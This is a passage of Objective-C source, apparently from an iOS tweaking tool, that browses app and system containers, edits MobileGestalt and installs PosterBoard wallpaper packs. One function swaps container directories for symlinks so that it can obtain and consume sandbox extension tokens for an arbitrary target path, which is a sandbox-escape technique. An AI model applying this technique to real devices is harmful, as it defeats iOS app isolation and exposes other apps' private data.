    if (g.set_part) bq_safe_u64(g.set_part, q, part);
    if (g.set_flags) bq_safe_u64(g.set_flags, q, flags);
    if (x && p_xpc_release) bq_safe_xpc_release(x);
    void *res = bq_safe_result(q);
    char *copy = NULL;
    if (res && g.get_path) {
        const char *p = bq_safe_path(res);
        if (p) copy = strdup(p);
    }
    bq_safe_free(q);
    return copy;
}

NSDictionary *BQProbeClass2Parts(NSString *target) {
    if (!bq_mcm_query_ready()) return @{@"error": @"MCM query functions unavailable"};
    NSMutableDictionary *r = [NSMutableDictionary dictionary];
    NSString *bundle = [[NSBundle mainBundle] bundleIdentifier];
    NSMutableDictionary *paths = [NSMutableDictionary dictionary];
    for (uint64_t p = 0; p <= 6; p++) {
        char *cp = bq_query_part_path(2, bundle, p, 0x100000000ULL);
        NSString *path = cp ? [NSString stringWithUTF8String:cp] : nil;
        if (cp) free(cp);
        BQLog(@"c2 part %llu -> %@", p, path ?: @"(null)");
        if (path.length) {
            paths[@(p).stringValue] = path;
            r[@(p).stringValue] = path;
        }
    }
    for (uint64_t p = 2; p <= 6; p++) {
        NSString *path = paths[@(p).stringValue];
        if (!path.length) continue;
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) {
            BQLog(@"c2 move p%llu: not a dir", p);
            continue;
        }
        NSString *bak = [path stringByAppendingString:@".bqpartprobe"];
        unlink(bak.fileSystemRepresentation);
        errno = 0;
        int mv = rename(path.fileSystemRepresentation, bak.fileSystemRepresentation);
        BQLog(@"c2 move p%llu %@ -> %d errno=%d", p, path, mv, errno);
        if (mv != 0) continue;
        unlink(path.fileSystemRepresentation);
        errno = 0;
        int sl = symlink(target.fileSystemRepresentation, path.fileSystemRepresentation);
        BQLog(@"c2 symlink p%llu -> %d errno=%d", p, sl, errno);
        if (sl == 0) {
            void *q = bq_safe_create();
            if (q) {
                bq_safe_u64(g.set_class, q, 2);
                BQXPCObject x = p_xpc_string_create ? bq_safe_xpc(bundle.UTF8String) : NULL;
                if (g.set_ids) bq_safe_object(g.set_ids, q, x);
                if (g.set_part) bq_safe_u64(g.set_part, q, p);
                if (g.set_flags) bq_safe_u64(g.set_flags, q, 0x8100000000ULL);
                if (x && p_xpc_release) bq_safe_xpc_release(x);
                void *res = bq_safe_result(q);
                char *tok = res && g.copy_token ? bq_safe_token(res) : NULL;
                int64_t h = (tok && g.consume) ? bq_safe_consume(tok) : -1;
                BQLog(@"c2 p%llu result=%p token=%s consume=%lld", p, res, tok ? "YES" : "NO", (long long)h);
                if (tok) free(tok);
                if (h >= 0) {
                    NSString *marker = [path stringByAppendingPathComponent:
                        [NSString stringWithFormat:@".bqpartprobe_%d", getpid()]];
                    int fd = open(marker.fileSystemRepresentation, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
                    if (fd >= 0) {
                        write(fd, "ok", 2);
                        close(fd);
                        unlink(marker.fileSystemRepresentation);
                        BQLog(@"c2 p%llu marker OK", p);
                    } else {
                        BQLog(@"c2 p%llu marker fail errno=%d", p, errno);
                    }
                    bq_safe_release(h);
                }
                bq_safe_free(q);
            }
            unlink(path.fileSystemRepresentation);
        }
        rename(bak.fileSystemRepresentation, path.fileSystemRepresentation);
    }
    return r;
}


NSArray<NSString *> *BQContainerRoots(void) {
    return @[
        @"/var/mobile/Containers/Data/Application",
        @"/var/mobile/Containers/Shared/AppGroup",
        @"/var/containers/Shared/SystemGroup",
        @"/var/containers/Data/System",
        @"/var/mobile/Containers/Data/InternalDaemon",
        @"/var/mobile/Containers/Data/PluginKitPlugin",
    ];
}

NSArray<NSString *> *BQListContainers(NSString *root) {
    char *lst = bq_list(root.fileSystemRepresentation, 400000);
    if (!lst) return @[];
    NSString *s = [NSString stringWithUTF8String:lst];
    free(lst);
    NSMutableArray *out = [NSMutableArray array];
    for (NSString *line in [s componentsSeparatedByString:@"\n"]) {
        if (line.length) [out addObject:line];
    }
    [out sortUsingSelector:@selector(localizedCaseInsensitiveCompare:)];
    return out;
}

NSDictionary *BQContainerInfo(NSString *container) {
    NSData *data = BQReadPath(container, @".com.apple.mobile_container_manager.metadata.plist", NULL);
    if (!data.length) return @{};
    id plist = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
    return [plist isKindOfClass:[NSDictionary class]] ? plist : @{};
}

static NSString *bq_path_in_container(NSString *container, NSString *rel, NSString **linkOut, int64_t *handleOut) {
    if (rel.isAbsolutePath) return nil;
    for (NSString *part in [rel componentsSeparatedByString:@"/"]) {
        if ([part isEqualToString:@".."] || [part isEqualToString:@"."]) return nil;
    }
    NSString *link = nil;
    int64_t h = BQEscape(container, &link);
    if (h < 0) return nil;
    NSString *p = rel.length ? [link stringByAppendingPathComponent:rel] : link;
    NSString *root = link.stringByResolvingSymlinksInPath;
    NSString *resolved = p.stringByResolvingSymlinksInPath;
    if (![resolved isEqual:root] && ![resolved hasPrefix:[root stringByAppendingString:@"/"]]) {
        BQEndEscape(h); return nil;
    }
    if (linkOut) *linkOut = link;
    if (handleOut) *handleOut = h;
    return p;
}

NSArray<NSString *> *BQListPath(NSString *container, NSString *rel, NSString **err) {
    int64_t h = -1;
    NSString *p = bq_path_in_container(container, rel, NULL, &h);
    if (!p) { if (err) *err = @"escape failed"; return @[]; }
    NSError *e = nil;
    NSArray *items = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:p error:&e];
    BQEndEscape(h);
    if (!items) { if (err) *err = e.localizedDescription ?: @"list failed"; return @[]; }
    return [items sortedArrayUsingSelector:@selector(localizedCaseInsensitiveCompare:)];
}

NSData *BQReadPath(NSString *container, NSString *rel, NSString **err) {
    int64_t h = -1;
    NSString *p = bq_path_in_container(container, rel, NULL, &h);
    if (!p) { if (err) *err = @"escape failed"; return nil; }
    NSError *e = nil;
    NSData *data = nil;
    @try { data = [NSData dataWithContentsOfFile:p options:0 error:&e]; }
    @catch (NSException *exception) { if (err) *err = exception.reason; }
    @finally { BQEndEscape(h); }
    if (!data && err && !*err) *err = e.localizedDescription ?: @"read failed";
    return data;
}

BOOL BQWritePath(NSString *container, NSString *rel, NSData *data, NSString **err) {
    if (![VTAccessManager.shared checkWorkingDirectory:err]) return NO;
    BOOL gestalt = [[[container stringByAppendingPathComponent:rel] stringByStandardizingPath] isEqual:BQMobileGestaltPath()];
    if (gestalt) {
        id value = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
        if (![value isKindOfClass:NSDictionary.class] || ![value[@"CacheExtra"] isKindOfClass:NSDictionary.class]) { if (err) *err = @"Нельзя записать повреждённый MobileGestalt."; return NO; }
        if (![NSThread.currentThread.threadDictionary[@"VTReplaying"] boolValue] && !BQLoadGestalt(err)) return NO;
    }
    NSString *journal = VTBeginChange(container, rel, err);
    if (!journal) return NO;
    int64_t h = -1;
    NSString *p = bq_path_in_container(container, rel, NULL, &h);
    if (!p) { if (err) *err = @"escape failed"; return NO; }
    NSError *e = nil; BOOL ok = NO;
    @try {
        [[NSFileManager defaultManager] createDirectoryAtPath:p.stringByDeletingLastPathComponent withIntermediateDirectories:YES attributes:nil error:&e];
        NSData *before = [NSData dataWithContentsOfFile:p];
        ok = gestalt ? bq_write_data(p, data, err) : [data writeToFile:p options:NSDataWritingAtomic error:&e];
        if (ok) ok = [[NSData dataWithContentsOfFile:p] isEqualToData:data];
        if (!ok && before) {
            if (gestalt) bq_write_data(p, before, NULL);
            else [before writeToFile:p atomically:YES];
        }
    } @catch (NSException *exception) { if (err) *err = exception.reason; }
    @finally { BQEndEscape(h); }
    VTFinishChange(journal, ok);
    if (!ok && err && !*err) *err = e.localizedDescription ?: @"Запись не прошла проверку; исходная копия сохранена.";
    return ok;
}

BOOL BQDeletePath(NSString *container, NSString *rel, NSString **err) {
    if ([[[container stringByAppendingPathComponent:rel] stringByStandardizingPath] isEqual:BQMobileGestaltPath()]) { if (err) *err = @"Удаление MobileGestalt заблокировано. Используйте восстановление оригинала или Full Boot."; return NO; }
    NSString *journal = VTBeginChange(container, rel, err);
    if (!journal) return NO;
    int64_t h = -1;
    NSString *p = bq_path_in_container(container, rel, NULL, &h);
    if (!p) { if (err) *err = @"escape failed"; return NO; }
    NSError *e = nil;
    BOOL ok = NO;
    @try { ok = [[NSFileManager defaultManager] removeItemAtPath:p error:&e]; }
    @catch (NSException *exception) { if (err) *err = exception.reason; }
    @finally { BQEndEscape(h); }
    VTFinishChange(journal, ok);
    if (!ok && err && !*err) *err = e.localizedDescription ?: @"delete failed";
    return ok;
}

NSDictionary *BQStatPath(NSString *container, NSString *rel, NSString **err) {
    int64_t h = -1;
    NSString *p = bq_path_in_container(container, rel, NULL, &h);
    if (!p) { if (err) *err = @"escape failed"; return nil; }
    struct stat st;
    int r = stat(p.fileSystemRepresentation, &st);
    BQEndEscape(h);
    if (r != 0) { if (err) *err = [NSString stringWithFormat:@"stat: %s", strerror(errno)]; return nil; }
    return @{@"isDir": @(S_ISDIR(st.st_mode)), @"size": @(st.st_size)};
}

BOOL BQCheckAccess(NSString *target, BOOL writable, NSString **err) {
    if (![VTAccessManager.shared allowPrivateOperations:err]) return NO;
    if (writable && ![VTAccessManager.shared checkWorkingDirectory:err]) return NO;
    NSString *link = nil;
    int64_t h = BQEscape(target, &link);
    if (h < 0) {
        if (err) *err = [NSString stringWithFormat:NSLocalizedString(@"escape failed (%lld)", nil), (long long)h];
        return NO;
    }
    BOOL ok = NO;
    if (writable) {
        NSString *leaf = [@".trac3cape_probe_" stringByAppendingString:NSUUID.UUID.UUIDString];
        NSString *p = [link stringByAppendingPathComponent:leaf];
        int fd = open(p.fileSystemRepresentation, O_RDWR | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
        if (fd >= 0) {
            NSData *marker = [NSUUID.UUID.UUIDString dataUsingEncoding:NSUTF8StringEncoding];
            NSMutableData *check = [NSMutableData dataWithLength:marker.length];
            BOOL wrote = write(fd, marker.bytes, marker.length) == (ssize_t)marker.length;
            BOOL synced = fsync(fd) == 0;
            BOOL seeked = lseek(fd, 0, SEEK_SET) == 0;
            BOOL readBack = read(fd, check.mutableBytes, check.length) == (ssize_t)marker.length;
            ok = wrote && synced && seeked && readBack && [check isEqualToData:marker];
            if (!ok && err) *err = @"Не пройдена проверка записи и повторного чтения тестового файла";
            close(fd);
            if (unlink(p.fileSystemRepresentation) != 0) {
                ok = NO;
                if (err) *err = [NSString stringWithFormat:@"Не удалось удалить тестовый файл: %s", strerror(errno)];
            }
        } else {
            if (err) *err = [NSString stringWithFormat:@"open %@ failed: %s", target, strerror(errno)];
        }
    } else {
        DIR *d = opendir(link.fileSystemRepresentation);
        if (d) { ok = YES; closedir(d); }
        else if (err) *err = [NSString stringWithFormat:@"opendir %@ failed: %s", target, strerror(errno)];
    }
    BQEndEscape(h);
    return ok;
}

// ------------------------------------------------------------- ZIP / unzip ---
static uint16_t bq_rd16(const uint8_t *p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static uint32_t bq_rd32(const uint8_t *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

static NSData *bq_inflate_raw(const uint8_t *src, NSUInteger srcLen, NSUInteger dstLen) {
    if (!src || srcLen == 0) return nil;
    z_stream zs;
    memset(&zs, 0, sizeof(zs));
    if (inflateInit2(&zs, -MAX_WBITS) != Z_OK) return nil;
    NSUInteger cap = dstLen ? dstLen : (srcLen * 4 + 4096);
    NSMutableData *out = [NSMutableData dataWithLength:cap];
    if (!out) { inflateEnd(&zs); return nil; }
    zs.next_in = (Bytef *)src;
    zs.avail_in = (uInt)srcLen;
    zs.next_out = (Bytef *)out.mutableBytes;
    zs.avail_out = (uInt)cap;
    int r = inflate(&zs, Z_FINISH);
    NSUInteger produced = cap - zs.avail_out;
    inflateEnd(&zs);
    if (r != Z_STREAM_END) return nil;
    out.length = produced;
    return out;
}

// Modern PosterBoard packs can contain more descriptors and metadata than the
// original small test archives. Keep extraction bounded for normal iOS memory
// pressure while allowing substantially larger valid packs through validation.
static const NSUInteger kMaxTendiesArchiveBytes = 256U * 1024U * 1024U;
static const uint32_t kMaxTendiesEntryBytes = 64U * 1024U * 1024U;
static const uint64_t kMaxTendiesExpandedBytes = 512ULL * 1024ULL * 1024ULL;
static const uint16_t kMaxTendiesEntries = 16384;

static BOOL bq_zip_path_ok(NSString *name, NSString **cleanOut) {
    if (!name.length) return NO;
    NSString *clean = [name stringByReplacingOccurrencesOfString:@"\\" withString:@"/"];
    if ([clean hasPrefix:@"/"] || [clean hasPrefix:@"~"]) return NO;
    for (NSString *c in [clean componentsSeparatedByString:@"/"]) {
        if ([c isEqualToString:@".."] || [c isEqualToString:@"."]) return NO;
    }
    for (NSString *component in [clean componentsSeparatedByString:@"/"]) {
        if ([component isEqualToString:@"__MACOSX"] || [component isEqualToString:@".DS_Store"] ||
            [component isEqualToString:@".AppleDouble"] || [component hasPrefix:@"._"]) return NO;
    }
    if (cleanOut) *cleanOut = clean;
    return YES;
}

static BOOL bq_unzip_data(NSData *data, NSString *dest, NSString **err) {
    const uint8_t *b = data.bytes;
    NSUInteger n = data.length;
    if (n < 22) { if (err) *err = @"short zip"; return NO; }
    NSInteger eocd = -1;
    for (NSInteger i = (NSInteger)n - 22; i >= 0; i--) {
        if (bq_rd32(b + i) == 0x06054b50) { eocd = i; break; }
    }
    if (eocd < 0) { if (err) *err = @"EOCD not found"; return NO; }
    uint16_t entries = bq_rd16(b + eocd + 10);
    uint32_t cdSize = bq_rd32(b + eocd + 12);
    uint32_t cdOff = bq_rd32(b + eocd + 16);
    if ((NSUInteger)cdOff + cdSize > n) { if (err) *err = @"bad central directory"; return NO; }
    if (entries > kMaxTendiesEntries) { if (err) *err = @"ZIP contains too many entries"; return NO; }

    NSFileManager *fm = [NSFileManager defaultManager];
    [fm createDirectoryAtPath:dest withIntermediateDirectories:YES attributes:nil error:nil];
    NSUInteger p = cdOff;
    int files = 0;
    uint64_t expandedBytes = 0;
    for (uint16_t i = 0; i < entries; i++) {
        if (p + 46 > n || bq_rd32(b + p) != 0x02014b50) break;
        uint16_t method = bq_rd16(b + p + 10);
        uint32_t csize = bq_rd32(b + p + 20);
        uint32_t usize = bq_rd32(b + p + 24);
        uint16_t nameLen = bq_rd16(b + p + 28);
        uint16_t extraLen = bq_rd16(b + p + 30);
        uint16_t commentLen = bq_rd16(b + p + 32);
        uint32_t localOff = bq_rd32(b + p + 42);
        if (p + 46 + nameLen > n) break;
        NSString *rawName = [[NSString alloc] initWithBytes:b + p + 46 length:nameLen encoding:NSUTF8StringEncoding];
        if (!rawName) rawName = [[NSString alloc] initWithBytes:b + p + 46 length:nameLen encoding:NSISOLatin1StringEncoding];
        p += 46 + nameLen + extraLen + commentLen;
        if (usize > kMaxTendiesEntryBytes || csize > kMaxTendiesArchiveBytes ||
            expandedBytes > kMaxTendiesExpandedBytes - (uint64_t)usize) {
            if (err) *err = [NSString stringWithFormat:@"ZIP entry exceeds safe size limits: %@", rawName ?: @"(invalid name)"];
            return NO;
        }
        expandedBytes += usize;
        if (csize == 0xFFFFFFFF || usize == 0xFFFFFFFF || localOff == 0xFFFFFFFF) {
            BQLog(@"zip: ZIP64 entry skipped: %@", rawName);
            continue;
        }
        NSString *name = nil;
        if (!bq_zip_path_ok(rawName, &name)) continue;
        if ([name hasSuffix:@"/"]) {
            [fm createDirectoryAtPath:[dest stringByAppendingPathComponent:name]
          withIntermediateDirectories:YES attributes:nil error:nil];
            continue;
        }
        if ((NSUInteger)localOff + 30 > n || bq_rd32(b + localOff) != 0x04034b50) continue;
        uint16_t lnameLen = bq_rd16(b + localOff + 26);
        uint16_t lextraLen = bq_rd16(b + localOff + 28);
        NSUInteger dataOff = localOff + 30 + lnameLen + lextraLen;
        if (dataOff + csize > n) continue;
        NSData *out = nil;
        if (method == 0) {
            out = [NSData dataWithBytes:b + dataOff length:csize];
        } else if (method == 8) {
            out = bq_inflate_raw(b + dataOff, csize, usize);
        } else {
            BQLog(@"zip: unsupported method %u for %@", method, name);
            continue;
        }
        if (!out) { BQLog(@"zip: inflate failed for %@", name); continue; }
        NSString *full = [dest stringByAppendingPathComponent:name];
        [fm createDirectoryAtPath:[full stringByDeletingLastPathComponent]
      withIntermediateDirectories:YES attributes:nil error:nil];
        if (![out writeToFile:full atomically:YES]) {
            BQLog(@"zip: write failed for %@", name);
            continue;
        }
        files++;
    }
    BQLog(@"zip: extracted %d file(s) to %@", files, dest);
    if (files == 0) { if (err) *err = @"zip contained no files"; return NO; }
    return YES;
}

// ------------------------------------------------------ descriptor helpers ---
static NSArray<NSString *> *bq_children(NSString *dir) {
    NSError *e = nil;
    NSArray *a = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:&e];
    if (!a) { BQLog(@"list %@ failed: %@", dir, e); return @[]; }
    return a;
}

static BOOL bq_is_descriptor_container_name(NSString *name) {
    NSString *l = name.lowercaseString;
    return [l isEqualToString:@"descriptor"] || [l isEqualToString:@"descriptors"] ||
           [l isEqualToString:@"ordered-descriptor"] || [l isEqualToString:@"ordered-descriptors"] ||
           [l isEqualToString:@"video-descriptor"] || [l isEqualToString:@"video-descriptors"];
}

static BOOL bq_is_descriptor(NSString *dir) {
    for (NSString *c in bq_children(dir)) {
        if ([c isEqualToString:@"com.apple.posterkit.provider.descriptor.identifier"]) return YES;
    }
    return NO;
}

static void bq_add_descriptor_folders(NSString *dir, NSMutableArray<NSString *> *out) {
    for (NSString *c in bq_children(dir)) {
        if ([c isEqualToString:@"__MACOSX"] || [c isEqualToString:@".DS_Store"]) continue;
        NSString *candidate = [dir stringByAppendingPathComponent:c];
        BOOL isDirectory = NO;
        if (![[NSFileManager defaultManager] fileExistsAtPath:candidate isDirectory:&isDirectory] ||
            !isDirectory || !bq_is_descriptor(candidate)) {
            BQLog(@"zip: skipped non-descriptor entry %@", c);
            continue;
        }
        [out addObject:candidate];
    }
}

static NSArray<NSString *> *bq_find_descriptors(NSString *root) {
    // Returns a flat list of descriptor folder paths. The caller decides the target
    // provider by inspecting the folder's parent chain.
    NSMutableArray<NSString *> *result = [NSMutableArray array];
    NSArray<NSString *> *top = bq_children(root);
    for (NSString *name in top) {
        if ([name isEqualToString:@"__MACOSX"]) continue;
        NSString *full = [root stringByAppendingPathComponent:name];
        NSString *l = name.lowercaseString;
        if ([l isEqualToString:@"container"]) {
            NSString *storeRoot = [full stringByAppendingPathComponent:@"Library/Application Support/PRBPosterExtensionDataStore"];
            NSArray *versions = bq_children(storeRoot);
            NSArray *sortedVersions = [versions sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) { return [b integerValue] - [a integerValue]; }];
            for (NSString *version in sortedVersions) {
                NSString *extRoot = [storeRoot stringByAppendingPathComponent:[version stringByAppendingPathComponent:@"Extensions"]];
                if (![[NSFileManager defaultManager] fileExistsAtPath:extRoot]) continue;
                for (NSString *ext in bq_children(extRoot)) {
                    NSString *desc = [[extRoot stringByAppendingPathComponent:ext]
                                      stringByAppendingPathComponent:@"descriptors"];
                    if ([[NSFileManager defaultManager] fileExistsAtPath:desc]) {
                        bq_add_descriptor_folders(desc, result);
                    }
                }
                if (result.count) return result;
            }
        }
    }
    for (NSString *name in top) {
        if ([name isEqualToString:@"__MACOSX"]) continue;
        NSString *full = [root stringByAppendingPathComponent:name];
        NSString *l = name.lowercaseString;
        if ([l isEqualToString:@"video-descriptor"] || [l isEqualToString:@"video-descriptors"] ||
            [l isEqualToString:@"descriptor"] || [l isEqualToString:@"descriptors"] ||
            [l isEqualToString:@"ordered-descriptor"] || [l isEqualToString:@"ordered-descriptors"]) {
            bq_add_descriptor_folders(full, result);
        }
    }
    if (result.count) return result;

    NSDirectoryEnumerator *en = [[NSFileManager defaultManager] enumeratorAtPath:root];
    for (NSString *rel in en) {
        if ([rel.lastPathComponent isEqualToString:@"__MACOSX"]) continue;
        NSString *full = [root stringByAppendingPathComponent:rel];
        BOOL isDir = NO;
        if (![[NSFileManager defaultManager] fileExistsAtPath:full isDirectory:&isDir] || !isDir) continue;
        if (bq_is_descriptor_container_name(rel.lastPathComponent)) {
            bq_add_descriptor_folders(full, result);
        } else if (bq_is_descriptor(full)) {
            [result addObject:full];
        }
    }
    return result;
}

static void bq_randomize_descriptor(NSString *dir) {
    unsigned ident = 9999 + arc4random_uniform(90000);
    NSFileManager *fm = [NSFileManager defaultManager];
    NSDirectoryEnumerator *en = [fm enumeratorAtPath:dir];
    for (NSString *rel in en) {
        NSString *name = rel.lastPathComponent;
        NSString *full = [dir stringByAppendingPathComponent:rel];
        if ([name isEqualToString:@"com.apple.posterkit.provider.descriptor.identifier"]) {
            [[NSString stringWithFormat:@"%u", ident]
                writeToFile:full atomically:YES encoding:NSUTF8StringEncoding error:nil];
        } else if ([name isEqualToString:@"com.apple.posterkit.provider.contents.userInfo"] ||
                   [name hasSuffix:@"Wallpaper.plist"]) {
            NSMutableDictionary *d = [NSMutableDictionary dictionaryWithContentsOfFile:full];
            if (d) {
                if ([name hasSuffix:@"Wallpaper.plist"]) d[@"identifier"] = @(ident);
                else d[@"wallpaperRepresentingIdentifier"] = @(ident);
                [d writeToFile:full atomically:YES];
            }
        }
    }
}

// ------------------------------------------------------------ PosterBoard ---
NSArray<NSString *> *BQPosterBoardExtensions(void) {
    return @[bq_uses_modern_posters() ? kPBCollectionsModern : kPBCollections, kPBMercury, kPBPhotos];
}

NSString *BQPosterBoardDescriptorsPath(NSString *ext) {
    NSString *container = [[NSUserDefaults standardUserDefaults] stringForKey:@"BQPBContainer"];
    if (!container.length) return nil;
    return [container stringByAppendingPathComponent:
            [NSString stringWithFormat:@"Library/Application Support/PRBPosterExtensionDataStore/%@/Extensions/%@/descriptors",
             bq_pb_store_version(container), ext]];
}

static NSInteger bq_pb_candidate_score(NSString *path) {
    NSString *link = nil;
    int64_t h = BQEscape(path, &link);
    if (h < 0) return 0;
    NSString *prb = [link stringByAppendingPathComponent:@"Library/Application Support/PRBPosterExtensionDataStore"];
    struct stat st;
    NSInteger score = (stat(prb.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) ? 1 : 0;
    if (score) {
        NSArray *versions = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:prb error:nil];
        for (NSString *version in versions) {
            if (version.integerValue <= 0 || version.integerValue > 1000) continue;
            NSString *extensions = [prb stringByAppendingPathComponent:[version stringByAppendingPathComponent:@"Extensions"]];
            BOOL isDir = NO;
            if ([[NSFileManager defaultManager] fileExistsAtPath:extensions isDirectory:&isDir] && isDir) {
                score = 2;
                for (NSString *provider in BQPosterBoardExtensions()) {
                    NSString *descriptors = [[extensions stringByAppendingPathComponent:provider] stringByAppendingPathComponent:@"descriptors"];
                    if ([[NSFileManager defaultManager] fileExistsAtPath:descriptors isDirectory:&isDir] && isDir) { score = 3; break; }
                }
                if (score == 3) break;
            }
        }
    }
    BQEndEscape(h);
    return score;
}

static BOOL bq_is_pb_container(NSString *path) { return bq_pb_candidate_score(path) >= 2; }

NSString *BQFindPosterBoardContainer(NSString **err) {
    NSString *cached = [[NSUserDefaults standardUserDefaults] stringForKey:@"BQPBContainer"];
    if (cached.length && bq_is_pb_container(cached)) return cached;

    NSArray *roots = @[
        @"/var/mobile/Containers/Data/Application",
        // Some iOS 27 builds keep system app containers under this root.
        @"/var/containers/Data/System",
        @"/var/mobile/Containers/Data/InternalDaemon",
        @"/var/mobile/Containers/Data/PluginKitPlugin",
    ];
    for (NSString *root in roots) {
        char *lst = bq_list(root.fileSystemRepresentation, 400000);
        if (!lst) continue;
        NSString *s = [NSString stringWithUTF8String:lst];
        free(lst);
        NSArray *lines = [s componentsSeparatedByString:@"\n"];
        NSString *best = nil;
        NSInteger bestScore = 0;
        NSUInteger n = 0;
        for (NSString *line in lines) {
            if (!line.length) continue;
            n++;
            NSInteger score = bq_pb_candidate_score(line);
            // A real provider directory is a definitive match; avoid probing
            // every remaining inode on normal devices.
            if (score == 3) {
                best = line;
                bestScore = score;
                break;
            }
            if (score > bestScore || (score == bestScore && score > 0 && [line compare:best options:NSLiteralSearch] == NSOrderedAscending)) {
                best = line;
                bestScore = score;
            }
            if (n % 500 == 0) BQLog(@"PB scan: %lu", (unsigned long)n);
        }
        if (best.length && bestScore >= 2) {
            [[NSUserDefaults standardUserDefaults] setObject:best forKey:@"BQPBContainer"];
            [[NSUserDefaults standardUserDefaults] synchronize];
            BQLog(@"PosterBoard container: %@ score=%ld", best, (long)bestScore);
            return best;
        }
    }
    if (err) *err = @"PosterBoard container not found";
    return nil;
}

static BOOL bq_ensure_pb_descriptors(NSString *container, NSString *ext, NSString **err) {
    NSString *target = [container stringByAppendingPathComponent:
        [NSString stringWithFormat:@"Library/Application Support/PRBPosterExtensionDataStore/%@/Extensions/%@/descriptors",
         bq_pb_store_version(container), ext]];
    NSString *link = nil;
    int64_t h = BQEscape(container, &link);
    if (h < 0) {
        if (err) *err = [NSString stringWithFormat:@"escape to PB container failed (%lld)", (long long)h];
        return NO;
    }
    NSString *rel = [target substringFromIndex:container.length];
    NSString *p = [link stringByAppendingPathComponent:rel];
    BOOL ok = [[NSFileManager defaultManager] createDirectoryAtPath:p
                                        withIntermediateDirectories:YES attributes:nil error:nil];
    BQEndEscape(h);
    return ok;
}

static BOOL bq_overlay_directory_recursive(NSString *source, NSString *destination, NSString *backupRoot,
                                           NSMutableArray<NSDictionary *> *journal, NSUInteger *backupIndex,
                                           BOOL *rollbackIncomplete, NSError **error) {
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL sourceIsDirectory = NO;
    if (![fm fileExistsAtPath:source isDirectory:&sourceIsDirectory] || !sourceIsDirectory) {
        if (error) *error = [NSError errorWithDomain:NSCocoaErrorDomain code:NSFileNoSuchFileError userInfo:nil];
        return NO;
    }

    BOOL destinationIsDirectory = NO;
    BOOL destinationExists = [fm fileExistsAtPath:destination isDirectory:&destinationIsDirectory];
    if (destinationExists && !destinationIsDirectory) {
        NSString *backup = [backupRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"%lu", (unsigned long)(*backupIndex)++]];
        if (![fm moveItemAtPath:destination toPath:backup error:error]) return NO;
        [journal addObject:@{@"kind": @"file", @"path": destination, @"backup": backup}];
        destinationExists = NO;
    }
    if (!destinationExists) {
        if (![fm createDirectoryAtPath:destination withIntermediateDirectories:NO attributes:nil error:error]) return NO;
        [journal addObject:@{@"kind": @"directory", @"path": destination}];
    }

    NSArray<NSString *> *children = [fm contentsOfDirectoryAtPath:source error:error];
    if (!children) return NO;
    for (NSString *child in children) {
        if ([child isEqualToString:@".DS_Store"] || [child hasPrefix:@"._"] ||
            [child isEqualToString:@"__MACOSX"] || [child isEqualToString:@".AppleDouble"]) continue;
        NSString *src = [source stringByAppendingPathComponent:child];
        NSString *dst = [destination stringByAppendingPathComponent:child];
        BOOL childIsDirectory = NO;
        if (![fm fileExistsAtPath:src isDirectory:&childIsDirectory]) continue;
        if (childIsDirectory) {
            if (!bq_overlay_directory_recursive(src, dst, backupRoot, journal, backupIndex, rollbackIncomplete, error)) return NO;
            continue;
        }

        NSString *backup = nil;
        if ([fm fileExistsAtPath:dst]) {
            backup = [backupRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"%lu", (unsigned long)(*backupIndex)++]];
            if (![fm moveItemAtPath:dst toPath:backup error:error]) return NO;
        }
        NSString *staged = [dst stringByAppendingFormat:@".bq-stage-%@", NSUUID.UUID.UUIDString];
        if (![fm copyItemAtPath:src toPath:staged error:error] || ![fm moveItemAtPath:staged toPath:dst error:error]) {
            [fm removeItemAtPath:staged error:nil];
            if (backup && ![fm moveItemAtPath:backup toPath:dst error:nil]) {
                *rollbackIncomplete = YES;
                BQLog(@"container overlay: immediate restore failed for %@", dst);
            }
            return NO;
        }
        NSMutableDictionary *entry = [@{@"kind": @"file", @"path": dst} mutableCopy];
        if (backup) entry[@"backup"] = backup;
        [journal addObject:entry];
    }
    return YES;
}

static BOOL bq_overlay_directory(NSString *source, NSString *destination, NSError **error) {
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL sourceIsDirectory = NO;
    if (![fm fileExistsAtPath:source isDirectory:&sourceIsDirectory] || !sourceIsDirectory) {
        if (error) *error = [NSError errorWithDomain:NSCocoaErrorDomain code:NSFileNoSuchFileError userInfo:nil];
        return NO;
    }

    NSString *backupRoot = [destination stringByAppendingPathComponent:
                            [NSString stringWithFormat:@".bq-tendies-backup-%@", NSUUID.UUID.UUIDString]];
    if (![fm createDirectoryAtPath:backupRoot withIntermediateDirectories:NO attributes:nil error:error]) return NO;
    NSMutableArray<NSDictionary *> *journal = [NSMutableArray array];
    NSUInteger backupIndex = 0;
    BOOL rollbackIncomplete = NO;
    BOOL ok = bq_overlay_directory_recursive(source, destination, backupRoot, journal, &backupIndex, &rollbackIncomplete, error);
    if (!ok) {
        for (NSDictionary *entry in journal.reverseObjectEnumerator) {
            NSString *path = entry[@"path"];
            if ([entry[@"kind"] isEqualToString:@"directory"]) {
                NSError *removeError = nil;
                if ([fm fileExistsAtPath:path] && ![fm removeItemAtPath:path error:&removeError]) {
                    rollbackIncomplete = YES;
                    BQLog(@"container overlay rollback: remove %@ failed: %@", path, removeError.localizedDescription ?: @"unknown error");
                }
            } else {
                [fm removeItemAtPath:path error:nil];
                NSString *backup = entry[@"backup"];
                if (backup && ![fm moveItemAtPath:backup toPath:path error:nil]) {
                    rollbackIncomplete = YES;
                    BQLog(@"container overlay rollback: restore %@ failed", path);
                }
            }
        }
    }
    if (ok || !rollbackIncomplete) {
        [fm removeItemAtPath:backupRoot error:nil];
    } else if (error) {
        *error = [NSError errorWithDomain:NSCocoaErrorDomain code:NSFileWriteUnknownError
